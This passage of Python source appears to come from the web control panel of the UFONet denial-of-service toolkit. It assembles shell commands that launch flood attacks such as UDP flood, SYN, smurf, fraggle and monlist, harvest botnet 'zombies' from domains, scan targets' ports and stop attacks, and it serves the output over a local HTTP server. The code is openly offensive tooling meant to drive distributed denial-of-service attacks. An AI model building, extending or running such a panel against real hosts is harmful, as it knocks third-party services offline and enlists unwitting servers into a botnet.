                    cmd += _flag + " '"+str(pGet[_native])+"' "
            # Native duration-bounded network modules (no root required).
            for _native, _flag in (("telnetiac", "--telnet-iac"),
                                   ("udpflood", "--udp-flood"),
                                   ("tcpconnect", "--tcp-connect")):
                if pGet.get(_native):
                    cmd += _flag + " '"+str(pGet[_native])+"' "
            need_root = any([flag_ufosyn, flag_spray, flag_smurf, flag_xmas, flag_nuke, flag_tachyon, flag_monlist, flag_fraggle, flag_sniper, flag_ufoack, flag_uforst, flag_droper, flag_overlap, flag_pinger, flag_ufoudp, flag_newmod])
            if need_root:
                self.pages["/cmd_attack"] = "<pre>Waiting for attacking results...\n[root required] type the sudo password in the terminal</pre>"
            cmd = (root_cmd if need_root else nonroot_cmd) + cmd
            runcmd = cmd + end_cmd
        if page == "/cmd_attack_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close() 
            with open('/tmp/out', 'r') as f:
                self.pages["/cmd_attack_update"] = "<pre>"+f.read()+"<pre>"
        if page == "/cmd_inspect":
            self.pages["/cmd_inspect"] = "<pre>Waiting for inspecting results...</pre>"
            target = pGet["target"]
            target=urllib.parse.unquote(target) 
            runcmd = "("+python_version+" -i ufonet -i "+shlex.quote(target)+" "+ cmd_options + "|tee /tmp/out) &"
        if page == "/cmd_inspect_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close()
            with open('/tmp/out', 'r') as f:
                self.pages["/cmd_inspect_update"] = "<pre>"+f.read()+"<pre>"
        if page == "/cmd_abduction":
            self.pages["/cmd_abduction"] = "<pre>Waiting for abduction results...</pre>"
            target = pGet["target"]
            target=urllib.parse.unquote(target)
            runcmd = "("+python_version+" -i ufonet -x "+shlex.quote(target)+" "+ cmd_options + "|tee /tmp/out) &"
        if page == "/cmd_abduction_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close()
            with open('/tmp/out', 'r') as f:
                self.pages["/cmd_abduction_update"] = "<pre>"+f.read()+"<pre>"
        if page == "/cmd_harvest":
            self.pages["/cmd_harvest"] = "<div style='text-align:center;padding:20px'>Waiting for harvest results...</div>"
            domain = urllib.parse.unquote(pGet.get("domain", "")).strip()
            loop = pGet.get("loop", "") == "1"
            every = urllib.parse.unquote(pGet.get("every", "")).strip()
            # never let two harvesters fight over botnet/zombies.txt
            try:
                subprocess.call("pkill -f \"ufonet --harvest '", shell=True)
                subprocess.call("pkill -f 'ufonet --harvest-loop'", shell=True)
            except Exception:
                pass
            if loop:
                watch = 'botnet/harvest.txt'
                try:
                    with open(watch, 'w') as _wf:
                        for _d in [d.strip() for d in domain.split(',') if d.strip()]:
                            _wf.write(_d + os.linesep)
                    msg = "[Info] [AI] AUTO-HARVEST watchlist: " + domain + "\n"
                except Exception as _we:
                    msg = "[Warning] [AI] Cannot write watchlist: " + str(_we) + "\n"
                open('/tmp/out', 'w').write(msg)
                every_opt = " --harvest-interval " + shlex.quote(every) if every else ""
                runcmd = "("+python_version+" -u -i ufonet --harvest-loop --harvest-watchlist "+shlex.quote(watch)+every_opt+" "+ cmd_options + "|tee -a /tmp/out) &"
                self.pages["/cmd_harvest"] = "<pre>[AI] AUTO-HARVEST daemon starting (cycles every "+(every or '600')+"s)...</pre>"
            else:
                runcmd = "("+python_version+" -i ufonet --harvest "+shlex.quote(domain)+" "+ cmd_options + "|tee /tmp/out; echo '[Info] [AI] End of harvest.' >> /tmp/out) &"
        if page == "/cmd_harvest_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close()
            with open('/tmp/out', 'r') as f:
                self.pages["/cmd_harvest_update"] = "<pre>"+f.read()+"<pre>"
        if page == "/cmd_xray":
            self.pages["/cmd_xray"] = "<div style='text-align:center;padding:20px'>Waiting for X-Ray results&hellip;<br><small>[root required] type the sudo password in the terminal</small></div>"
            open('/tmp/out', 'w').close()
            target = urllib.parse.unquote(pGet.get("target", "")).strip()
            ports = urllib.parse.unquote(pGet.get("ports", "")).strip()
            xp = (" --xray-ps "+shlex.quote(ports)) if ports else ""
            runcmd = "(sudo "+python_version+" -u -i ufonet --xray "+shlex.quote(target)+xp+" "+ cmd_options + "|tee /tmp/out; echo '[Info] [AI] End of xray.' >> /tmp/out) &"
        if page == "/cmd_xray_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close()
            with open('/tmp/out', 'r') as f:
                self.pages["/cmd_xray_update"] = "<pre>"+f.read()+"<pre>"
        if page == "/cmd_stop":
            self.pages["/cmd_stop"] = "<pre>[AI] Operation halted.</pre>"
            try:
                subprocess.call("pkill -f \"ufonet -a '\"; pkill -f \"ufonet -m '\"; pkill -f \"ufonet -i '\"; pkill -f \"ufonet -x '\"; pkill -f \"ufonet --harvest '\"; pkill -f \"ufonet --harvest-loop'\"; pkill -f \"ufonet --xray '\"", shell=True)
            except Exception:
                pass
        ctype = "text/html"
        if page.find(".js") != -1:
            ctype = "application/javascript"
        elif page.find(".txt") != -1:
            ctype = "text/plain"
        elif page.find(".ico") != -1:
            ctype = "image/x-icon"
        elif page.find(".png") != -1:
            ctype = "image/png"
        elif page.find(".css") != -1:
            ctype = "text/css"
        if page in self.pages:
            return dict(run=runcmd, code="200 OK", html=self.pages[page], ctype=ctype)
        return dict(run=runcmd, code="404 Error", html="404 Error<br><br>Page not found...", ctype=ctype)

class Command(object):
    def __init__(self, cmd):
        self.cmd = cmd
        self.process = None

    def run(self, timeout):
        def target():
            self.process = subprocess.Popen(self.cmd, shell=True)
        thread = threading.Thread(target=target)
        thread.start()
        thread.join(timeout)
        if thread.is_alive():
            self.process.terminate()
            thread.join()

if __name__ == "__main__":
    webbrowser.open('http://127.0.0.1:9999', new=1)
    tcpsock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    tcpsock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    tcpsock.bind((host, port))
    while True:
        tcpsock.listen(4)
        (clientsock, (ip, c_port)) = tcpsock.accept()
        newthread = ClientThread(ip, c_port, clientsock)
        newthread.start()
